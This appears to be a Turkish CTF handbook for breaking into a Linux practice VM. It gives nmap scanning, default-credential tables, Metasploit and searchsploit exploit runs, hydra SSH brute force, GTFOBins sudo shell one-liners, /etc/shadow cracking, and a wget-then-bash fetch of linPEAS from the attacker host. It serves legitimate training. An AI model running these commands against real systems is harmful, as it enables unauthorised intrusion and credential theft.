# Linux Sanal Makine — CTF El Rehberi

Sana `.ova` veya `.vmdk` uzantılı bir sanal makine verilir. Onu açar, Kali'den bulur, içeri girer ve `root` olursun. Genellikle iki flag vardır: biri normal kullanıcıda, biri `/root` klasöründe.

> **Bu rehberdeki örnek adresler:** Hedef makine `10.0.2.5`, Kali `10.0.2.4`. Komutlarda bunları kendi adreslerinle değiştir.
>
> Yalnızca yarışmanın verdiği makineye dokun. Makine Windows ise [VM_Windows rehberine](VM_Windows.md) geç.

## Sırayla yap

- [ ] [1. Makineyi aç](#1-makineyi-aç)
- [ ] [2. Kali ile aynı ağa koy](#2-kali-ile-aynı-ağa-koy)
- [ ] [3. IP adresini bul](#3-ip-adresini-bul)
- [ ] [4. Açık kapılara bak](#4-açık-kapılara-bak)
- [ ] [5. Makineye gir](#5-makineye-gir)
- [ ] [6. Root ol](#6-root-ol)

## Ne görüyorsun?

Takıldığın yerdeki satırı bul.

**Dışarıdayım:**

| Gördüğün | Git |
|---|---|
| Makine açılmıyor, hata veriyor | [1](#1-makineyi-aç) |
| Makine açıldı, giriş ekranı parola istiyor | Normaldir, oradan girmeyeceksin. Kali'den bul → [2](#2-kali-ile-aynı-ağa-koy), [3](#3-ip-adresini-bul) |
| `netdiscover` hedefi göstermiyor | Ağ ayarı → [2](#2-kali-ile-aynı-ağa-koy) |
| IP'yi buldum, ne yapacağım? | [4](#4-açık-kapılara-bak) |
| nmap kapıları listeledi | [Hangi kapıda ne yapacağım?](#hangi-kapıda-ne-yapacağım) |
| 80, 443 veya 8080 açık | Önce siteye bak → [4.1](#41-web-sitesi-varsa) |
| nmap program adı ve sürümü gösterdi | [Bilindik sürümler](#bilindik-sürümler), yoksa [5.2](#52-searchsploit-ile) |
| 21 veya 445 açık | Parolasız girmeyi dene, dosyaları indir → [tablo](#hangi-kapıda-ne-yapacağım) |
| Yalnızca 22 ve 80 açık | Kullanıcı adı ve parola sitededir → [4.1](#41-web-sitesi-varsa) |
| Site bir ada yönleniyor (`abc.local`), açılmıyor | Adı tanıt: `echo '10.0.2.5 abc.local' \| sudo tee -a /etc/hosts` |
| Kullanıcı adı veya parola buldum | [5](#5-makineye-gir) |
| Sitede komut çalıştırabiliyorum, dosya yükleyebiliyorum | [Reverse shell](ReverseShell.md) |

**İçerideyim:**

| Gördüğün | Git |
|---|---|
| `$` işareti geldi | İlk flag: `cat /home/*/user.txt`, sonra [6](#6-root-ol) |
| "Permission denied" | Yetkin az → [6](#6-root-ol) |
| `sudo -l` bir program gösterdi | [6.2](#62-gtfobins-nasıl-kullanılır) |
| linPEAS çok uzun çıktı verdi | Yalnızca sarı üstüne kırmızı satırlar → [6.1](#61-önce-otomatik-tara-linpeas) |
| Başka bir kullanıcı var | Bulduğun parolayı onda da dene: `su kullanici` |
| `#` işareti veya `uid=0` | Root oldun: `cat /root/*.txt` |

## 1. Makineyi aç

| Dosya | VirtualBox | VMware |
|---|---|---|
| `.ova` | `File > Import Appliance` → dosyayı seç → `Import` | `File > Open` → dosyayı seç → `Import` |
| `.vmx` | Yanındaki `.vmdk` dosyasını kullan (alt satır) | `File > Open` → dosyayı seç |
| `.vmdk` | `New` → disk adımında `Use an Existing Virtual Hard Disk File` | `New Virtual Machine > Custom` → `Use an existing virtual disk` |
| `.zip`, `.7z` | Önce aç | Önce aç |

**Açılmıyorsa:**

| Sorun | Çözüm |
|---|---|
| VMware "did not pass OVF" diyor | `Retry` düğmesine bas |
| "VT-x" veya "AMD-V" hatası | Bilgisayarın BIOS ayarından `Virtualization` seçeneğini aç |
| Siyah ekran | Diğer programda dene (VirtualBox yerine VMware veya tersi) |

Açılınca **snapshot al**. Makineyi bozarsan geri dönersin.

## 2. Kali ile aynı ağa koy

Kali ve hedef aynı ağda değilse birbirini görmez.

**VirtualBox — NAT Network:**

1. `File > Tools > Network Manager` aç (yeni sürümde soldaki `Network`).
2. `NAT Networks` sekmesinde `Create` düğmesine bas.
3. Kali'nin `Settings > Network` ayarında `Attached to: NAT Network` seç.
4. **Hedef makinede de aynısını yap.** İkisinde de aynı ağ adı seçili olsun.

> `NAT` ile `NAT Network` farklıdır. Yalnızca `NAT` seçersen makineler birbirini göremez.

**VMware — NAT:** İki makinede de `VM > Settings > Network Adapter > NAT` seç. Bu kadar.

## 3. IP adresini bul

Kali'de kendi adresine bak:

```bash
ip a
```

`10.0.2.4` gibi bir adres görürsün. İlk üç sayı ağın adıdır. Aynı ağdaki makineleri listele:

```bash
sudo netdiscover -r 10.0.2.0/24
```

Çıkmazsa bunu dene:

```bash
nmap -sn 10.0.2.0/24
```

Sonu `.1`, `.2`, `.3`, `.254` olanlar ve Kali'nin kendisi hedef değildir. Kalan adres hedefindir.

**Bulamadıysan:** İki makinenin ağ ayarını tekrar kontrol et, hedefi yeniden başlat, 2 dakika bekle. Yine yoksa makineyi diğer programda aç.

## 4. Açık kapılara bak

```bash
nmap -sV 10.0.2.5
```

Bu hızlıdır. Sen sonuçlara bakarken başka bir terminalde bütün kapıları tarat:

```bash
nmap -sC -sV -p- 10.0.2.5
```

`VERSION` sütunundaki **program adı ve sürüm** çok önemlidir, not al.

### Hangi kapıda ne yapacağım?

| Kapı | Ne? | İlk ne yap? |
|---|---|---|
| 21 | FTP | `ftp 10.0.2.5` → kullanıcı `anonymous`, parola boş → `ls`, `get dosya` |
| 22 | SSH | Kullanıcı adı ve parola bulunca: `ssh kullanici@10.0.2.5` |
| 23 | Telnet | `telnet 10.0.2.5` → **karşılama yazısını oku**, parola orada olabilir. `root:root`, `admin:admin` dene |
| 80, 443 | Web sitesi | **Tarayıcıda aç:** `http://10.0.2.5` → [4.1](#41-web-sitesi-varsa) |
| 139, 445 | Dosya paylaşımı | `smbclient -L //10.0.2.5 -N` → paylaşıma gir: `smbclient //10.0.2.5/PAYLASIM -N` |
| 1524 | Açık bırakılmış kabuk | `nc 10.0.2.5 1524` → doğrudan içeridesin |
| 2049 | NFS paylaşımı | `showmount -e 10.0.2.5` → `sudo mount -t nfs 10.0.2.5:/KLASOR /mnt` |
| 3306 | MySQL | `mysql -h 10.0.2.5 -u root` (parolasız dene) |
| 5432 | PostgreSQL | `psql -h 10.0.2.5 -U postgres` → parola `postgres` |
| 5900 | VNC (uzak ekran) | `vncviewer 10.0.2.5` → parola `password` |
| 6379 | Redis | `redis-cli -h 10.0.2.5` → `keys *` |
| 8080, 8180 | Tomcat veya ikinci site | Tarayıcıda aç → `/manager/html` → `tomcat:tomcat` |
| 10000 | Webmin | Tarayıcıda aç: `https://10.0.2.5:10000` |
| Başka | Bilmiyorum | `nc 10.0.2.5 KAPI` → çıkan yazıyı oku, `help` yaz |

### Bilindik sürümler

CTF makinelerinde sık çıkar. nmap bunlardan birini gösterdiyse doğrudan Metasploit'te dene ([nasıl?](#51-metasploit-ile-en-kolayı)):

| nmap'te gördüğün | Metasploit'te ara |
|---|---|
| `vsftpd 2.3.4` | `search vsftpd_234` |
| `ProFTPD 1.3.5` | `search proftpd_modcopy` |
| `Samba 3.0.20` | `search usermap_script` |
| `UnrealIRCd` (6667) | `search unreal_ircd` |
| `distccd` (3632) | `search distcc_exec` |
| Tomcat ve parolasını buldun | `search tomcat_mgr_upload` |
| `Webmin 1.890` - `1.920` | `search webmin_backdoor` |
| Sitede `Drupal 7` yazıyor | `search drupalgeddon2` |

### 4.1. Web sitesi varsa

Çoğu makinede giriş buradandır. Sırayla:

1. **Tarayıcıda gez.** Her sayfaya tıkla, yazan isimleri not al; kullanıcı adı olabilir.
2. `Ctrl+U` ile kaynak koda bak: `<!--` ile başlayan gizli notları oku.
3. Adresin sonuna `/robots.txt` yaz.
4. Gizli sayfaları tarat:

```bash
gobuster dir -u http://10.0.2.5 -w /usr/share/wordlists/dirb/common.txt -x php,txt
```

5. Bulduğun sayfaları tarayıcıda aç.
6. Giriş sayfası varsa `admin:admin`, `admin:password` dene.
7. Site **WordPress** ise: `wpscan --url http://10.0.2.5 -e u`

8. Kutulara ve adresteki değerlere [bu tablodaki](Web.md#ne-görüyorsun) satırları dene. VM'lerde en çok [komut çalıştırma](Web.md#8-command-injection), [dosya yükleme](Web.md#10-dosya-yükleme), [LFI](Web.md#9-lfi-dosya-okuma) ve [SQL Injection](Web.md#6-sql-injection) çıkar.

Komut çalıştırabildiysen veya dosya yükleyebildiysen → [Reverse shell](ReverseShell.md)

## 5. Makineye gir

| Elindeki | Yap |
|---|---|
| Eski sürüm | [5.1. Metasploit](#51-metasploit-ile-en-kolayı), olmazsa [5.2. searchsploit](#52-searchsploit-ile) |
| Kullanıcı adı **ve** parola | `ssh kullanici@10.0.2.5` |
| Yalnızca kullanıcı adı | Parola denet (aşağıda) |
| `id_rsa` dosyası | `chmod 600 id_rsa`, sonra `ssh -i id_rsa kullanici@10.0.2.5` |
| Sitede komut çalıştırabiliyorum veya dosya yükleyebiliyorum | [Reverse shell](ReverseShell.md) |
| Parolalı ZIP | [Misc rehberi](Misc.md#2-parolalı-dosyalar) |

**Parola denetme** (yasak değilse):

```bash
hydra -l kullanici -P /usr/share/wordlists/rockyou.txt ssh://10.0.2.5
```

Makinedeki web sitesinde isimler, hobiler varsa parola onlardan olabilir: [siteden parola listesi üret](Wordlistler/OzelListe.md)

> **Altın kural:** Bulduğun her parolayı her kullanıcıda dene. Web sitesinde bulduğun parola SSH'de de çalışabilir.

SSH `no matching host key type` hatası verirse: `ssh -oHostKeyAlgorithms=+ssh-rsa kullanici@10.0.2.5`

**İçeri girince** ilk flag'i al:

```bash
ls -la
cat user.txt
```

### 5.1. Metasploit ile (en kolayı)

Örnek: nmap `vsftpd 2.3.4` gösterdi.

```text
msfconsole
search vsftpd_234
use 0
set RHOSTS 10.0.2.5
set LHOST 10.0.2.4
run
```

- `RHOSTS` hedefin adresi, `LHOST` Kali'nin adresidir. `LHOST` kabul edilmezse o satırı atla.
- Listede birden fazla sonuç varsa doğru olanın numarasını yaz: `use 1`
- Çalıştıysa `id` yaz. `uid=0(root)` görürsen doğrudan root oldun.
- `meterpreter >` yazıyorsa önce `shell` yaz.

### 5.2. searchsploit ile

Hazır exploit'leri bilgisayarında arar, internetsiz çalışır.

```bash
searchsploit vsftpd 2.3.4
```

Çıktı buna benzer; sağdaki sayı exploit'in numarasıdır:

```text
vsftpd 2.3.4 - Backdoor Command Execution              | unix/remote/49757.py
vsftpd 2.3.4 - Backdoor Command Execution (Metasploit) | unix/remote/17491.rb
```

Bulunduğun klasöre kopyala, oku, çalıştır:

```bash
searchsploit -m 49757
head -40 49757.py
python3 49757.py 10.0.2.5
```

- Yolunda `remote` yazan içeri girmek, `local` yazan root olmak içindir. `dos` işine yaramaz.
- `.py` dosyasını `python3`, `.sh` dosyasını `bash` ile çalıştır. `.rb` ise Metasploit'te ara.
- Dosyanın başında nasıl kullanılacağı yazar. Bazılarında IP adresini `nano` ile dosyanın içine yazman gerekir.
- `No module named 'telnetlib'` hatası: `pip install standard-telnetlib --break-system-packages`

## 6. Root ol

### 6.1. Önce otomatik tara: linPEAS

linPEAS makineyi senin yerine tarar ve açıkları **renkli** gösterir.

**Yarışmadan önce** [bu sayfadan](https://github.com/peass-ng/PEASS-ng/releases) `linpeas.sh` dosyasını indir.

**1. Kali'de**, dosyanın olduğu klasörde:

```bash
python3 -m http.server 8000
```

**2. Hedef makinede:**

```bash
cd /tmp
wget http://10.0.2.4:8000/linpeas.sh
bash linpeas.sh
```

**3. Çıktıya bak.** Çok uzundur, hepsini okuma. **Sarı zemin üstüne kırmızı** yazılara odaklan:

| linPEAS'te gördüğün | Yap |
|---|---|
| `NOPASSWD` | [6.3](#63-elle-bak), 1. satır |
| `SUID` başlığında renkli program | [6.3](#63-elle-bak), 2. satır |
| `password`, `config.php`, `.bak` | Parolayı al, `su root` ile dene |
| `cron` başlığında renkli betik | [6.3](#63-elle-bak), 4. satır |
| `CVE-...` veya sistemin sürümü renkli | Numarayı `searchsploit --cve` ve Google ile ara. Önce diğerlerini dene |

### 6.2. GTFOBins nasıl kullanılır?

Bazı programlar root yetkisiyle çalışınca sana root kabuğu verebilir. [GTFOBins](https://gtfobins.org/) bunların hazır komutlarını listeler.

**Örnek:** Makinede `sudo -l` yazdın ve bunu gördün:

```text
(root) NOPASSWD: /usr/bin/find
```

Yani `find` programını root olarak, parolasız çalıştırabilirsin.

1. [gtfobins.org](https://gtfobins.org/) sitesini aç, `find` ara, üzerine tıkla.
2. `Shell` başlığında **`Sudo`** sekmesine bas.
3. Oradaki komutu kopyala, **başına `sudo` ekle**:

```bash
sudo find . -exec /bin/sh \; -quit
```

4. `id` yaz. `uid=0(root)` görüyorsan root oldun.

Program SUID listesinden çıktıysa aynı sayfada **`SUID`** sekmesindeki komutu kullan, başına `sudo` ekleme.

İnternet olmayan yarışmalar için sık çıkanlar:

| `sudo -l` çıktısındaki program | Komut |
|---|---|
| `find` | `sudo find . -exec /bin/sh \; -quit` |
| `vim`, `vi` | `sudo vim -c ':!/bin/sh'` |
| `nano` | `sudo nano` → `Ctrl+R`, `Ctrl+X` → `reset; sh 1>&0 2>&0` |
| `less`, `man` | Aç, sonra `!/bin/sh` yaz |
| `python3` | `sudo python3 -c 'import os; os.system("/bin/sh")'` |
| `awk` | `sudo awk 'BEGIN {system("/bin/sh")}'` |
| `cat`, `head`, `tail` | `sudo cat /root/root.txt` |
| `(ALL) ALL` | `sudo su` |

### 6.3. Elle bak

linPEAS çalışmadıysa veya bir şey bulamadıysa sırayla:

| | Komut | Ne arıyorsun? |
|---|---|---|
| 1 | `sudo -l` | Bir program çıkarsa GTFOBins → `Sudo` |
| 2 | `find / -perm -4000 -type f 2>/dev/null` | `find`, `vim`, `python`, `bash`, `nmap` gibi alışılmadık program → GTFOBins → `SUID` |
| 3 | `cat ~/.bash_history` | Yazılmış parola |
| 4 | `cat /etc/crontab` | root'un çalıştırdığı bir `.sh` dosyası. `ls -la` ile bak, değiştirebiliyor musun? |
| 5 | `ls -la /home/* /opt /var/backups` | Yedek dosya, not, `id_rsa` |
| 6 | `cat /var/www/html/*.php` | Veritabanı parolası. `su root` ile dene |
| 7 | `cat /etc/shadow` | Okunuyorsa `root` satırını `hash.txt` dosyasına kaydet, `john` ile kır |

SUID listesinde şunlar her zaman vardır, atla: `su`, `sudo`, `passwd`, `mount`, `umount`, `chsh`, `chfn`, `newgrp`, `gpasswd`, `pkexec`.

Daha fazlası: [Linux rehberi](Linux.md#4-yetki-yükseltme)

**Root oldun mu?** Son flag'i al:

```bash
cat /root/*.txt
```

## Takıldım

- [ ] nmap'i bütün kapılar için (`-p-`) çalıştırdım.
- [ ] Siteyi tarayıcıda gezdim, kaynak koda ve `robots.txt` dosyasına baktım.
- [ ] nmap'teki **her** program adını ve sürümünü Google'da `exploit` kelimesiyle arattım.
- [ ] Bulduğum her parolayı her kullanıcıda denedim.
- [ ] Sitede komut çalıştırma veya dosya yükleme bulduysam [reverse shell](ReverseShell.md) denedim.
- [ ] Sitede gördüğüm isimleri kullanıcı adı olarak denedim.
- [ ] Başka bir kullanıcıya geçtiysem `sudo -l` komutunu **tekrar** yazdım.
- [ ] Makine garip davranıyorsa snapshot'a döndüm.

> PİTO EduBounty — CTF El Rehberi. Terminal komutları Kali Linux için hazırlanmıştır.
